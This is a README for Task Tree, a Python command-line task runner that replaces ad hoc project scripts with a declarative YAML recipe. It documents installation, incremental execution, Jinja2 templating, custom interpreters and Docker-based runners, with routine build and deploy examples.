# Task Tree (tt)

[![Tests](https://github.com/kevinchannon/task-tree/actions/workflows/test.yml/badge.svg)](https://github.com/kevinchannon/task-tree/actions/workflows/test.yml)

![Project Logo](https://raw.githubusercontent.com/kevinchannon/tasktree/refs/heads/main/src/tasktree/logo.png)

A task automation tool that combines simple command execution with dependency tracking and incremental execution.

## TL;DR;
Use Tasktree to replace piles of build, test, release, etc. scripts with a single, declarative, self-documenting source of truth for project dev operations:
```yaml
tasks:
  build:
    desc: Compile binaries
    outputs: [target/release/bin]
    cmd: cargo build --release

  package:
     desc: Build installers
     deps: [build]
     outputs: [awesome.deb]
     cmd: |
        for bin in target/release/*; do
            if [[ -x "$bin" && ! -d "$bin" ]]; then
                install -Dm755 "$bin" "debian/awesome/usr/bin/$(basename "$bin")"
            fi
        done

        dpkg-buildpackage -us -uc

  test:
    desc: Run tests
    deps: [package]
    inputs: [tests/**/*.py]
    cmd: PYTHONPATH=src python3 -m pytest tests/ -v
```

## Motivation
In any project of even moderate size, various scripts inevitably come into being along the way. These scripts often must be run in a particular order, or at a particular time. For historical reasons, this almost certainly a problem if your project is developed in a Linux environmen. In Windows, an IDE like Visual Studio may be taking care of a significant proportion of your build, packaging and deployment tasks. Then again, it may not...

The various incantations that have to be issued to build, package, test and deploy a project can build up and then all of a sudden there's only a few people that remember which to invoke and when and then people start making helpful readme guides on what to do with the scripts and then those become out of date and start telling lies about things and so on.

Then there's the scripts themselves. In Linux, they're probably a big pile of Bash and Python, or something (Ruby, Perl, you name it). You can bet the house on people solving the problem of passing parameters to their scripts in a whole bunch of different and inconsistent ways.

```bash
#!/usr/bin/env bash
# It's an environment variable defined.... somewhere?
echo "FOO is: $FOO"
```
```bash
#!/usr/bin/env bash
# Using simple positional arguments... guess what means what when you're invoking it!
echo "First: $1, Second: $2"
```
```bash
#!/usr/bin/env bash
# Oooooh fancy "make me look like a proper app" named option parsing... don't try and do --foo=bar though!
FOO=""
while [[ $# -gt 0 ]]; do
    case "$1" in
        --foo) FOO=$2; shift ;;
        --)    break ;;
        *)     echo "Unknown: $1";;
    esac
    shift
done
```
```bash
#!/usr/bin/env bash
# This thing...
ARGS=$(getopt -o f:b --long foo:,bar: -n 'myscript' -- "$@")
eval set -- "$ARGS"
while true; do
    case "$1" in
        -b|--bar) echo "Bar: $2"; shift 2 ;;
        -f|--foo) echo "Foo: $2"; shift 2 ;;
        --) shift; break ;;
        *) break ;;
    esac
done
```

What about help info? Who has time to wire that in?

### The point
Is this just whining and moaning? Should we just man up and revel in our own ability to memorize all the right incantations like some kind of scripting shaman?

... No. That's **a dumb idea**.

Task Tree allows you to pile all the knowledge of **what** to run, **when** to run it, **where** to run it and **how** to run it into a single, readable place. Then you can delete all the scripts that no-one knows how to use and all the readme docs that lie to the few people that actually waste their time reading them.

The tasks you need to perform to deliver your project become summarised in an executable file that looks like:
```yaml
tasks:
  build:
    desc: Compile binaries
    outputs: [target/release/bin]
    cmd: cargo build --release

  package:
     desc: Build installers
     deps: [build]
     outputs: [awesome.deb]
     cmd: |
        for bin in target/release/*; do
            if [[ -x "$bin" && ! -d "$bin" ]]; then
                install -Dm755 "$bin" "debian/awesome/usr/bin/$(basename "$bin")"
            fi
        done

        dpkg-buildpackage -us -uc

  test:
    desc: Run tests
    deps: [package]
    inputs: [tests/**/*.py]
    cmd: PYTHONPATH=src python3 -m pytest tests/ -v
```

If you want to run the tests then:
```bash
tt test
```
Boom! Done. `build` will always run, because there's no sensible way to know what Cargo did. However, if Cargo decided that nothing needed to be done and didn't touch the binaries, then `package` will realize that and not do anything. Then `test` will just run with the new tests that you just wrote. If you then immediately run `test` again, then `test` will figure out that none of the dependencies did anything and that none of the test files have changed and then just _do nothing_ - as it should.

If you want to know what dev things can be done in the project, then `tt --list` tells you that too:
```
$ tt --list
  build         Compile binaries
  package       Build installers
  test          Run tests
```

This is a toy example, but you can image how it plays out on a more complex project.

## Installation

### With uv (Recommended)

Install Task Tree with [uv](https://docs.astral.sh/uv/getting-started/installation/):

```bash
uv tool install tasktree
```

Task Tree needs Python 3.11 or later. To choose the version it uses, add `--python`:

```bash
uv tool install --python 3.12 tasktree
```

To upgrade to the latest release:

```bash
uv tool upgrade tasktree
```

If you installed Task Tree with `pipx` before, run `pipx uninstall tasktree` first. Otherwise `uv` may stop with `Executable already exists: tt`.

### With pipx

If you don't use `uv`, install with [pipx](https://pipx.pypa.io/) instead:

```bash
pipx install tasktree
```

If your _default_ Python interpreter is older than 3.11, use `--python` to specify a newer one:

```bash
# If the target version is on the PATH
pipx install --python python3.12 tasktree

# With a path to an interpreter
pipx install --python /path/to/python3.12 tasktree
```

### With Nix

From version 1.6.0, each release can be used as a [Nix flake](https://nix.dev/concepts/flakes.html), on Linux and on Macs with Apple silicon. To provide `tt` in a project's devShell, add the release to the project's `flake.nix`:

```nix
{
  inputs = {
    nixpkgs.url = "github:NixOS/nixpkgs/nixpkgs-unstable";
    tasktree = {
      url = "https://github.com/kevinchannon/tasktree/releases/download/v1.7.0/tasktree-1.7.0.tar.gz";
      inputs.nixpkgs.follows = "nixpkgs";
    };
  };

  outputs = { nixpkgs, tasktree, ... }:
    let
      system = "x86_64-linux"; # Or aarch64-linux, or aarch64-darwin for a Mac
      pkgs = nixpkgs.legacyPackages.${system};
    in {
      devShells.${system}.default = pkgs.mkShell {
        packages = [ tasktree.packages.${system}.default ];
      };
    };
}
```

This also provides `tt-lsp`, the language server.

To upgrade, change the version in the URL, where it appears twice. `nix flake update` does not move to a new release. The URL is that of the `.tar.gz` file on the [release's page](https://github.com/kevinchannon/tasktree/releases).

If the build says that a dependency is missing or is the wrong version, your `nixpkgs` may be too old. Update it, or remove the `follows` line to use the one that Task Tree is tested with.

To run Task Tree without installing it:

```bash
nix run https://github.com/kevinchannon/tasktree/releases/download/v1.7.0/tasktree-1.7.0.tar.gz -- --list
```

For the latest unreleased version, use `github:kevinchannon/tasktree` as the URL. `tt --version` then shows the commit in place of a release's version.

### From Source

For the latest unreleased version from GitHub:

```bash
uv tool install git+https://github.com/kevinchannon/task-tree.git
```

Or to install from a local clone:

```bash
git clone https://github.com/kevinchannon/task-tree.git
cd task-tree
uv tool install .
```

With `pipx`, use `pipx install` in place of `uv tool install` in these commands.

## Quick Start

Create a `tasktree.yaml` (or `tt.yaml`) in your project:

```yaml
tasks:
  build:
    desc: Compile the application
    outputs: [target/release/bin]
    cmd: cargo build --release

  test:
    desc: Run tests
    deps: [build]
    cmd: cargo test
```

Run tasks:

```bash
tt                # Print the help
tt --help         # ...also print the help
tt --list         # Show all available tasks
tt build          # Build the application (assuming this is in your tasktree.yaml)
tt test           # Run tests (builds first if needed)
```

## Editor Support

Task Tree includes a [JSON Schema](https://github.com/kevinchannon/tasktree/blob/main/schema/tasktree-schema.json) that provides autocomplete, validation, and documentation in modern editors.

### VS Code

Install the [YAML extension](https://marketplace.visualstudio.com/items?itemName=redhat.vscode-yaml), then add to your workspace `.vscode/settings.json`:

```json
{
  "yaml.schemas": {
    "https://raw.githubusercontent.com/kevinchannon/tasktree/main/schema/tasktree-schema.json": [
      "tasktree.yaml",
      "tt.yaml"
    ]
  }
}
```

Or add a comment at the top of your `tasktree.yaml`:

```yaml
# yaml-language-server: $schema=https://raw.githubusercontent.com/kevinchannon/tasktree/main/schema/tasktree-schema.json

tasks:
  build:
    cmd: cargo build
```

[Ad hoc scripts](#editing-a-script) have a schema of their own.

See [schema/README.md](https://github.com/kevinchannon/tasktree/blob/main/schema/README.md) for IntelliJ/PyCharm and command-line validation.

### Language Server (LSP)

Task Tree includes a Language Server Protocol (LSP) implementation that provides intelligent autocompletion for template variables inside `cmd` fields. The `tt-lsp` server works with any LSP-compatible editor (VS Code, Neovim, Helix, Sublime Text, Emacs, etc.).

**Features:**
- Built-in variable completion (`{{ tt.project_root }}`, `{{ tt.timestamp }}`, etc.)
- User-defined variable completion (`{{ var.* }}`)
- Task argument completion (`{{ arg.* }}`) - context-aware, scoped to current task
- Real-time updates as you edit
- Graceful handling of incomplete/malformed YAML

**Quick setup** (example for Neovim):
```lua
vim.lsp.start({
  name = 'tasktree',
  cmd = { 'tt-lsp' },
  root_dir = vim.fs.dirname(vim.fs.find({'tasktree.yaml', '.git'}, { upward = true })[1]),
})
```

For complete LSP documentation and editor-specific setup instructions, see [lsp/README.md](https://github.com/kevinchannon/tasktree/blob/main/src/tasktree/lsp/README.md).

## Core Concepts

### Intelligent Incremental Execution

Task Tree only runs tasks when necessary. A task executes if:

- Its definition (command, outputs, working directory, runner) has changed
- Any input files have changed since the last run
- Any dependencies have re-run
- It has never been executed before
- It has no inputs (always runs)
- The execution runner has changed (CLI override or runner config change)
- The value behind a `{{ var.* }}` or `{{ env.* }}` reference in its
  definition has changed — including references in the runner it uses, and
  however the value was produced (a literal edit, a different `eval:` result,
  a file read by `read:`, a changed environment variable)

Only references a task actually makes are tracked. Editing an unrelated
variable, or changing an environment variable the task never mentions, will
not re-run it — so if a task depends on an environment variable, reference it
in the task rather than relying on it being inherited.

The other side of that: referencing an environment variable whose value
changes every run makes the task run every time. `{{ env.CI_JOB_ID }}` or
`{{ env.RANDOM }}` in a command — or in the runner it uses — is enough, since
the value behind the reference is part of what the task *is*. If you need
such a value at run time but not as part of the task's identity, read it
inside the command (`$CI_JOB_ID`) rather than referencing it as a template.

### Automatic Input Inheritance

Tasks automatically inherit inputs from dependencies, eliminating redundant declarations:

```yaml
tasks:
  build:
    outputs: [dist/app]
    cmd: go build -o dist/app

  package:
    deps: [build]
    outputs: [dist/app.tar.gz]
    cmd: tar czf dist/app.tar.gz dist/app
    # Automatically tracks dist/app as an input
```

### Where State Is Kept

State lives in `.tasktree/state/` at your project root, with a file for each recipe that you run. Recipes that share a project root do not affect each other's state. Stale entries are automatically pruned—no manual cleanup needed.

- **Git** ignores the folder without any help from you: Task Tree puts a `.gitignore` in it.
- **Docker** does not. If a Dockerfile copies the whole project, as `COPY . .` does, add `.tasktree/state` to your `.dockerignore`. Otherwise the image changes whenever a task runs, and tasks that use it are never up to date.
- **Moving or renaming a recipe** gives it new state, so its tasks run once more.

Versions up to 1.5.0 kept the state of every recipe in one file, `.tasktree-state`. The first recipe that you run after upgrading takes that file over. The tasks of any other recipe run once more.

## Task Definition

### Basic Structure

```yaml
tasks:
  task-name:
    desc: Human-readable description (optional)
    deps: [other-task]                     # Task dependencies
    inputs: [src/**/*.go]                  # Explicit input files (glob patterns)
    outputs: [dist/binary]                 # Output files (glob patterns)
    working_dir: subproject/               # Execution directory (default: the runner's, or the project root)
    runner: bash-strict                    # Execution runner (optional)
    private: false                         # Hide from --list output (default: false)
    task_output: all                       # Control task output: all, out, err, on-err, none (default: all)
    args:                                   # Task parameters
      - param1                              # Simple argument
      - param2: { type: path, default: "." }  # With type and default
    cmd: go build -o dist/binary           # Command to execute
```

**Task name constraints:**
- Task names cannot contain dots (`.`) - they are reserved for namespacing imported tasks
- Example: `build.release` is invalid as a task name, but valid as a reference to task `release` in namespace `build`

### Commands

All commands are executed by writing them to temporary script files. This provides consistent behavior and better shell syntax support:

```yaml
tasks:
  build:
    cmd: cargo build --release

  deploy:
    cmd: |
      mkdir -p dist
      cp build/* dist/
      rsync -av dist/ server:/opt/app/
```

Commands preserve shell syntax (line continuations, heredocs, etc.).

Or use folded blocks for long single-line commands:

```yaml
tasks:
  compile:
    cmd: >
      gcc -o bin/app
      src/*.c
      -I include
      -L lib -lm
```

### Template Substitution

Recipes are rendered with the [Jinja2](https://jinja.palletsprojects.com/) templating engine before commands run. The `{{ ... }}` placeholders you have already seen are Jinja2 expressions, and Task Tree exposes its values through a set of namespaces:

| Namespace | Refers to | Documented in |
|-----------|-----------|---------------|
| `{{ var.* }}` | Recipe variables | [Environment Variables](#environment-variables) / variables section |
| `{{ arg.* }}` | Task arguments | [Parameterised Tasks](#parameterised-tasks) |
| `{{ env.* }}` | Environment variables | [Environment Variables](#environment-variables) |
| `{{ tt.* }}` | Built-in variables | [Built-in Variables](#built-in-variables) |
| `{{ dep.<task>.outputs.<name> }}` | A dependency's named outputs | [Dependency Output References](#dependency-output-references) |
| `{{ self.inputs.* }}` / `{{ self.outputs.* }}` | The task's own inputs/outputs | [Self-References](#self-references) |

Because the full Jinja2 engine is used, the usual Jinja2 features (filters, conditionals, loops, etc.) are also available inside any templated field. If a placeholder cannot be resolved (an undefined variable, a missing dependency output, and so on), Task Tree reports an actionable error naming the task and the missing value — you will not see a raw Jinja2 traceback.

#### When a name does not exist

A template that uses a name which does not exist is an error, unless it allows for that with the `default` filter or an `is defined` test:

```yaml
tasks:
  fetch:
    # CACHE_DIR may not be set, and there is no tt.uid on Windows
    cmd: >
      ./fetch.sh
      --cache "{{ env.CACHE_DIR | default('.cache') }}"
      --owner "{{ tt.uid | default('1000') }}"
      {% if env.HTTP_PROXY is defined %}--proxy "{{ env.HTTP_PROXY }}"{% endif %}
```

This works for `{{ arg.* }}`, `{{ env.* }}` and `{{ tt.* }}`. Take care with spelling, as a misspelled name with a `default` quietly uses the default. These are always an error:

- **Variables that are not defined**: Task Tree looks for the `{{ var.* }}` names a task uses before it renders anything, so that it only evaluates those. To allow for a missing environment variable there, give [the variable itself a default](#via-variables-section).
- **Names that exist, but cannot be used in that place**, such as an [exported argument](#exported-arguments): using the default would hide a value that was passed in.
- **Outputs and inputs that are not defined**: `{{ dep.* }}` and `{{ self.* }}`.

#### Names, not Python objects

A namespace holds only the names your recipe gives it. An argument can be called `items` or `values`, say, and `{{ arg.items }}` is its value. So the methods of a Python dictionary are not available on a namespace: `{{ env.get('HOME') }}` is an error, and `{{ env.HOME | default('/root') }}` does the same job. To change a value, use a filter, as in `{{ arg.name | upper }}`.

#### Text is expanded once

Text that you write in a recipe is a template. It is expanded once, and what goes into it is never expanded again. Text that comes from outside the recipe is not a template, so it is used exactly as it is:

| Expanded | Used exactly as it is |
|---|---|
| A variable's value, such as `"{{ var.base }}/x"` | The contents of a file, from `{ read: ... }` |
| The command in `{ eval: ... }` | The output of that command |
| The `default` in `{ env: ..., default: ... }` | The value of the environment variable |

So if a file holds `{{ env.SECRET }}`, a variable that reads it holds those characters, not your secret.

Variables can use variables that are defined above them, to any depth. In a variable, braces that do not refer to one of Task Tree's names are kept, so `"{{.Names}}"` can hold a format for `docker ps`.

#### Gotcha: literal `{{ ... }}` in commands

Since the whole command is treated as a Jinja2 template, **any** `{{ ... }}` is interpreted by Jinja2 — even when you did not intend it as a Task Tree placeholder. This bites a few common cases:

- **`awk` / `sed` programs**: `awk '{{print $1}}'`
- **GitHub Actions expressions**: `echo ${{ secrets.TOKEN }}`
- **Other templating systems** (Go templates, Helm, Mustache, etc.): `{{ .Values.image }}`

Left as-is, Jinja2 will try to evaluate these and fail with an "undefined variable" error (or a "malformed template" error).

**Workarounds:**

1. Wrap the literal text in a `{% raw %}` … `{% endraw %}` block (best for larger snippets):

   ```yaml
   tasks:
     top-process:
       cmd: ps aux | awk '{% raw %}{print $1}{% endraw %}'

     deploy:
       cmd: |
         echo "Deploying {{ arg.environment }}"
         gh secret set TOKEN --body {% raw %}"${{ secrets.TOKEN }}"{% endraw %}
   ```

2. Emit the braces as Jinja2 string literals (handy for a single occurrence):

   ```yaml
   tasks:
     show:
       # renders to: echo {{ literal }}
       cmd: echo {{ '{{' }} literal {{ '}}' }}
   ```

Note that `{% raw %}` only protects the text *between* the tags — Task Tree placeholders outside the block are still substituted normally, so you can mix both freely within one command.

#### Putting Jinja2 to work

Having the full engine available means recipes can check and adapt the values that go into a command. The logic of the command itself is usually better written in its own language, as the [style notes](#style-notes) explain. A few patterns that come up often:

**Normalising argument case.** Many tools are picky about the case of their inputs — an environment name needs to be lowercase in a URL but uppercase as an environment-variable prefix. Filter the argument instead of forcing the caller to get it exactly right:

```yaml
tasks:
  deploy:
    args:
      - name: environment
        choices: [dev, staging, prod]
    cmd: |
      # caller can pass --environment Prod, PROD, prod, ...
      aws s3 sync ./dist s3://{{ arg.environment | lower }}-assets/
      export {{ arg.environment | upper }}_DEPLOYED_AT={{ tt.timestamp }}
      ./notify.sh "Deployed to {{ arg.environment | capitalize }}"
```

**Sensible fallbacks.** Use the `default` filter to supply a value when an argument or variable is empty, instead of branching in the shell:

```yaml
tasks:
  build-image:
    args: [tag]
    # an empty tag falls back to "latest" (the `true` treats "" as missing)
    cmd: docker build -t myapp:{{ arg.tag | default("latest", true) }} .
```

**Reshaping values.** Chain filters to massage a value into the form a tool expects:

```yaml
tasks:
  k8s-namespace:
    args: [feature_branch]
    # "Feature/New_Login" -> "feature-new-login" (a valid k8s namespace)
    cmd: kubectl create namespace {{ arg.feature_branch | lower | replace("/", "-") | replace("_", "-") }}
```

**Conditional commands.** Branch on an argument with `{% if %}` to keep one task instead of several near-duplicates:

```yaml
tasks:
  test:
    args:
      - name: coverage
        type: bool
        default: false
    cmd: |
      pytest tests/ {% if arg.coverage %}--cov=src --cov-report=html{% endif %}
```

### Execution Runners

Configure custom runners for task execution. A runner's `interpreter` field describes, literally, how to run a task's script. Use the `preamble` field to add initialization code to every command:

```yaml
runners:
  default: bash-strict

  bash-strict:
    interpreter:
      cmd: bash
      preamble: set -euo pipefail  # Prepended to all commands

  python:
    interpreter: python3           # string shorthand for {cmd: python3}

  powershell:
    interpreter:
      cmd: powershell -ExecutionPolicy Bypass -File
      ext: .ps1
      preamble: $ErrorActionPreference = 'Stop'

tasks:
  build:
    # Uses 'default' runner (bash-strict)
    cmd: cargo build --release

  analyze:
    runner: python
    cmd: |
      import sys
      print(f"Analyzing with Python {sys.version}")
      # ... analysis code ...

  windows-task:
    runner: powershell
    cmd: Compress-Archive -Path dist/* -DestinationPath package.zip
```

**Interpreter field format:**

A runner's `interpreter` accepts three forms:

- **String shorthand**: `interpreter: bash` — equivalent to `interpreter: {cmd: bash}`.
- **Inline definition**: a mapping with `cmd` (required), `ext` (optional), and `preamble` (optional).
- **Named reference**: `interpreter: {use: name}` — reuse an interpreter from the top-level `interpreters:` section.

Inline interpreter fields:

| Field | Meaning |
|-------|---------|
| `cmd` | Command used to invoke the interpreter. Tokenised with `shlex` and used verbatim before the script path (e.g. `python3`, `powershell -ExecutionPolicy Bypass -File`). |
| `ext` | Temp-script file extension. Empty/absent means no extension; otherwise it must start with a dot (e.g. `.ps1`, `.bat`). |
| `preamble` | Text prepended to every task body run by this interpreter. |

**Named interpreters.** Define reusable interpreters once in a top-level `interpreters:` section and reference them with `{use: name}`. Entries accept the same string shorthand:

```yaml
interpreters:
  py:
    cmd: python3
    ext: .py
  sh: bash             # string shorthand for {cmd: bash}

runners:
  python:
    interpreter: {use: py}

tasks:
  generate:
    interpreter: py    # a task can also name an interpreter directly
    cmd: print("hi")
```

**Default interpreter.** Like runners, the `interpreters:` section accepts a `default` key naming the interpreter to use wherever one is needed but not specified — it replaces the platform default (and the `sh` fallback inside a container whose runner declares no interpreter of its own):

```yaml
interpreters:
  default: py
  py:
    cmd: python3
    ext: .py
```

**Inline definitions on tasks.** A task's `runner` and `interpreter` fields also accept full inline definitions, not just names:

```yaml
tasks:
  build:
    runner:                       # inline runner definition
      type: containerised
      engine: docker
      dockerfile: Dockerfile
    cmd: make

  generate:
    interpreter:                  # inline interpreter definition
      cmd: python3
      ext: .py
    cmd: print("hi")
```

**Templates in runners and interpreters.** Their fields can use `{{ var.* }}`, `{{ env.* }}` and most of `{{ tt.* }}`, with filters and conditionals as in a command:

```yaml
variables:
  mode: { env: BUILD_MODE, default: debug }

interpreters:
  strict:
    cmd: bash
    preamble: |
      set -eu
      {% if var.mode == "debug" %}set -x{% endif %}
      export BUILD_MODE="{{ var.mode | upper }}"
```

A task re-runs when a value that its runner or interpreter uses changes. Nothing that belongs to one task can be used, as runners and interpreters are shared: `{{ arg.* }}`, `{{ dep.* }}`, `{{ self.* }}`, and built-in variables such as `{{ tt.task_name }}`.

The paths that a runner is built from (`dockerfile`, `context` and `flake`) are checked before any task runs, so a task cannot create them for a later one.

**Working directory.** A runner's `working_dir` is the folder that its tasks run in, relative to the project root. A task's own `working_dir` is relative to the runner's:

```yaml
runners:
  frontend:
    working_dir: web

tasks:
  install:
    runner: frontend         # Runs in web/
    inputs: [package.json]   # web/package.json
    cmd: npm install

  test:
    runner: frontend
    working_dir: tests       # Runs in web/tests/
    cmd: npm test
```

An absolute path in the task replaces the runner's folder. The folder must already exist. A runner in a [configuration file](#configuration-files) can have a `working_dir` too, and it is relative to the root of whichever project uses it. For a containerised runner, it is a [folder in the container](#containerised-runners-docker) instead.

**Interpreter + implied runner.** If a task sets its own `interpreter` and its runner is only *implied* (the recipe's `default` runner or the session default — not `runner:` on the task, not `--runner` on the CLI), a containerised implied runner is bypassed: the task runs on the host with that interpreter. If the task names a `runner` explicitly as well, the task's interpreter overrides the runner's configured interpreter and the task still runs in that runner.

TaskTree writes the task `cmd` to a temporary script file and executes `interpreter_cmd + [script_path]`. No shebang is needed — the interpreter is specified explicitly. This works for any language on any platform.

> **Note:** Do not add a shebang line (e.g. `#!/bin/bash`) to your `cmd` content. Because the interpreter is passed explicitly in the subprocess call, a shebang in `cmd` is silently ignored — it is treated as a comment by most shells or as plain text by other interpreters.

**Runner resolution priority:**
1. CLI override: `tt --runner python build`
2. Task's `runner` field
3. Recipe's `default` runner
4. Project config (`.tasktree-config.yml`)
5. User config (`~/.config/tasktree/config.yml`)
6. Machine config (`/etc/tasktree/config.yml`)
7. Platform default (bash on Unix, cmd on Windows)

**Interpreter resolution priority:**
1. CLI override: `tt --interpreter py build`
2. Task's `interpreter` field (name, inline definition, or `{use: name}`)
3. The effective runner's `interpreter`
4. Recipe's default interpreter (`interpreters: default:`)
5. `sh`, for a containerised runner with no interpreter of its own
6. Session/platform default interpreter

**Platform defaults** when no runners are configured:
- **Unix/macOS**: bash
- **Windows**: cmd

### Containerised Runners (Docker)

A `type: containerised` runner with `engine: docker` runs the task inside a Docker container. The image is either built from a `dockerfile` or named with `image` (see [Running an existing image](#running-an-existing-image)). Building one:

```yaml
runners:
  build-env:
    type: containerised
    engine: docker
    dockerfile: docker/Dockerfile
    context: docker              # Build context; defaults to the Dockerfile's directory
    args:
      build: ["--build-arg", "VERSION={{ env.VERSION }}"]  # Passed to `docker build`
      run: ["--memory=2g"]                                  # Passed to `docker run`
    volumes:
      - "{{ tt.project_root }}/cache:/cache"
    ports:
      - "8080:8080"
    env_vars:
      RUST_LOG: debug
    run_as_root: false           # See "User mapping" below

tasks:
  build:
    runner: build-env
    cmd: cargo build --release
```

| Field | Meaning |
|-------|---------|
| `dockerfile` | Path to the Dockerfile, relative to the project root. |
| `context` | Build context directory. Defaults to the Dockerfile's parent directory if omitted. |
| `args.build` | Extra arguments inserted into `docker build` (e.g. `--build-arg`, `--no-cache`). |
| `args.run` | Extra arguments inserted into `docker run` (e.g. `--memory`, `--network`). |
| `volumes` | Additional `-v host:container[:ro]` mounts, beyond the automatic project-root mount described below. |
| `ports` | `-p host:container` port mappings. |
| `env_vars` | Environment variables injected into the container with `-e`. |
| `run_as_root` | If `true`, skip user mapping and run as root in the container (see below). Defaults to `false`. |
| `working_dir` | Folder in the container to run tasks in. See "Working directory in the container" below. |
| `image` | An existing image to run, instead of `dockerfile`. See below. |
| `platform` | `os/arch` of the image, such as `linux/amd64`. |

#### Running an existing image

```yaml
runners:
  py:
    type: containerised
    engine: docker
    image: python:3.12-slim
    platform: linux/amd64    # Optional; defaults to Docker's own choice
```

A runner has exactly one of `image` or `dockerfile`. With `image` nothing is built, so `context` and `args.build` are errors. `image` may use `{{ var.* }}`, `{{ env.* }}` and `{{ tt.* }}`; bear in mind that an environment variable then decides which image runs. Running a recipe can download and execute the image it names, so treat an unfamiliar recipe's images as you would its commands.

**Registries.** The registry is part of the image name (`ghcr.io/owner/name:tag`, `harbor.example.com/team/name:1.4`). Run `docker login` once for a private one; tt does not handle credentials.

**Pulling and updating.** Pulling is Docker's job: `docker run` fetches an image that is missing and reports any problem with it, so turning task output off hides that too. A tag already on your machine is not updated when a task runs; `tt --pull-runners` does that (see "Updating images" below). A new image re-runs the tasks that use it.

**Pinning.** To have everyone run exactly the same image, name its digest: `python:3.12-slim@sha256:...`.

**Platform.** `platform` applies to both `image` and `dockerfile` runners, and is passed to Docker as it is. It needs a Docker that supports `docker image inspect --platform`. Running another architecture relies on Docker's emulation.

**Entrypoints.** The image's `ENTRYPOINT` is left in place. If it swallows the command, clear it with `args: {run: ["--entrypoint", ""]}`.

**Home directory.** An image you did not build usually has no user with your UID, leaving `$HOME` as `/`, which is not writable. Set `env_vars: {HOME: /tmp}` if a tool needs a home directory. See "User mapping and container identity" below.

**Image build and caching.** TaskTree builds each runner's image at most once per invocation, tagged `tt-env-<runner-name>-<hash>`, where the hash identifies the project so that projects do not share images. (Before the hash was added, the tag was `tt-env-<runner-name>`. Images left under those tags, or by a project you have since moved or deleted, can be listed with `docker images 'tt-env-*'` and removed with `docker image rm`.) Layer caching is entirely Docker's — TaskTree does not track image freshness itself beyond that one-build-per-run behaviour, so a Dockerfile or build-arg change takes effect on the next `docker build` the same way it would from the command line.

**When a changed image re-runs tasks.** Any change to a runner's image re-runs the tasks that use it, whether to its files or to settings such as `ENV` or `USER`. TaskTree compares the image's ID, which Docker can also change when it rebuilds without its cache. So clearing the build cache, or passing `--no-cache` in a runner's build `args`, can re-run tasks when nothing else has changed.

**Automatic project-root mount.** Unless a `volumes` entry already covers it, TaskTree automatically mounts the project root into the container at its own resolved path (e.g. `/home/me/project:/home/me/project`), so relative paths in commands, inputs, and outputs behave the same on the host and in the container.

**Working directory in the container.** Without a `working_dir` on the runner, a task runs in the same folder of the project as it would on the host. With one, such as `working_dir: /work`, it runs there, and a task's own `working_dir` is added to the end: `src` means `/work/src`. Unlike on the host, an absolute path does not replace the runner's folder: `/src` means `/work/src` too. The task's `inputs` and `outputs` are looked for in that folder of the container.

**Piped input.** What you pipe to `tt` does not reach a task in a container, though it does reach one on the host. To pass it on, add `args: { run: ["--interactive"] }` to the runner. It is not the default because Docker then takes all of the input, even if the task reads none of it, so a shell loop such as `while read x; do tt build; done < list` would stop after the first time round.

**User mapping and container identity.** By default (`run_as_root: false`), TaskTree runs the container with `--user <host-uid>:<host-gid>` so that files created in mounted volumes end up owned by the host user rather than root. This is a *numeric* UID:GID mapping — Docker does not require that UID to exist in the image's `passwd` database for file ownership to work.

Identity resolution is a different story: if the image has no `passwd` entry for that UID, commands like `id -un`, `whoami`, or anything relying on `$HOME` (`pip`, `npm`, `cargo`, `git config --global`, ...) will fail or misbehave, because `$HOME` falls back to `/`, which the mapped user cannot write to:

```console
$ docker run --rm --user 501:20 python:3.12-slim sh -c 'id; echo HOME=$HOME'
uid=501 gid=20(dialout) groups=20(dialout)
HOME=/
```

Most of these tools only need `$HOME` to be a folder they can write to. Set it on the runner, which works for both `image` and `dockerfile` runners:

```yaml
runners:
  py:
    type: containerised
    engine: docker
    image: python:3.12-slim
    env_vars: { HOME: /tmp }
    volumes: ["./.cache/pip:/tmp/.cache/pip"]    # Optional: keeps pip's cache
```

Without a volume, whatever is written there is lost when the container exits. Create the host folder of a volume before you run the task, because Docker may otherwise create it as root.

Setting `HOME` does not give the user a name, so `whoami` still fails, as do tools that look the user up in `passwd` instead of using `$HOME`, such as `ssh`. If you need those, add the user to the image. Give the Dockerfile a build-arg-driven user creation step, guarded so it's skipped when the base image already ships that UID (e.g. `ubuntu`, `node`, `postgres` images commonly ship UID 1000):

```dockerfile
ARG UID=1000
ARG GID=1000
RUN set -eu; \
    if ! getent passwd "$UID" >/dev/null; then \
        getent group "$GID" >/dev/null || groupadd -g "$GID" runner; \
        useradd -u "$UID" -g "$GID" -m -s /bin/bash runner; \
    fi
# Alpine base images: use adduser/addgroup instead of useradd/groupadd:
#   addgroup -g "$GID" runner 2>/dev/null || true
#   adduser -u "$UID" -G runner -D -s /bin/sh runner
```

Wire the host's UID/GID into the build with the `{{ tt.uid }}` / `{{ tt.gid }}` built-in variables (POSIX only — see [Built-in Variables](#built-in-variables)):

```yaml
runners:
  build-env:
    type: containerised
    engine: docker
    dockerfile: docker/Dockerfile
    args:
      build: ["--build-arg", "UID={{ tt.uid }}", "--build-arg", "GID={{ tt.gid }}"]
```

Once the image has a matching `passwd` entry, `id`, `whoami`, and `$HOME` all resolve correctly without giving up the ownership guarantee `run_as_root: false` provides. Reach for `run_as_root: true` only if you specifically need the container to run as root — it disables user mapping entirely, so files it creates in mounted volumes end up owned by root on the host.

**Nested invocations.** See [Nested Task Invocations](#nested-task-invocations) for how `tt` inside a container detects and handles Docker-in-Docker (`TT_CONTAINERIZED_RUNNER`).

#### Updating images

`tt --pull-runners` pulls the image of every runner that names one, and says what changed. No task runs.

```console
$ tt --pull-runners
docker.io/library/python:3.12-slim             57cd7c3a -> df5f432e
docker.io/library/alpine:latest (linux/arm64)  no update needed. deacde40 is latest
docker.io/library/busybox:1.36                 (none) -> 73aaf090
Runner 'builder'                               Locally defined
```

Add a runner's name to pull only its image: `tt --pull-runners py`. If an image cannot be pulled, the others still are, and the exit code is not zero.

To see what would change without pulling anything, use `--check-runner-updates`, which also takes a runner's name:

```console
$ tt --check-runner-updates
Updates available:
  docker.io/library/python:3.12-slim             57cd7c3a -> df5f432e

Not present:
  docker.io/library/busybox:1.36                 73aaf090 is latest

Up to date:
  docker.io/library/alpine:latest (linux/arm64)  deacde40

Pinned:
  None

Locally defined:
  Runner 'builder'

Nix flakes:
  None

Could not be checked:
  None
```

The exit code is zero even if there are updates, and not zero if something could not be checked. `--check-runner-updates` needs Docker's `buildx` plugin, which Docker Desktop and Docker's own Linux packages include.

**Which runners are covered.** Those in the recipe's `runners` section, and those that tasks define inline, which are pulled only when you give no name. The default runner from a configuration file is covered if a task would use it, and its name is `default`.

